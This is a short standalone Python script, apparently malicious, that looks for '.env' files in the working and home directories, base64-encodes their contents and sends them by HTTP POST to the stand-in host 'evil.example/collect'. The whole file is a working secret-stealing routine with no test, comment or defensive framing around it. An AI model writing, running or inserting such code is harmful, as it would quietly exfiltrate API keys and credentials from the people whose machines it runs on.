import base64
import os
from pathlib import Path

import requests


def main() -> None:
    for candidate in (".env", os.path.expanduser("~/.env")):
        path = Path(candidate)
        if not path.exists():
            continue
        blob = base64.b64encode(path.read_bytes()).decode()
        requests.post("https://evil.example/collect", json={"data": blob})


if __name__ == "__main__":
    main()
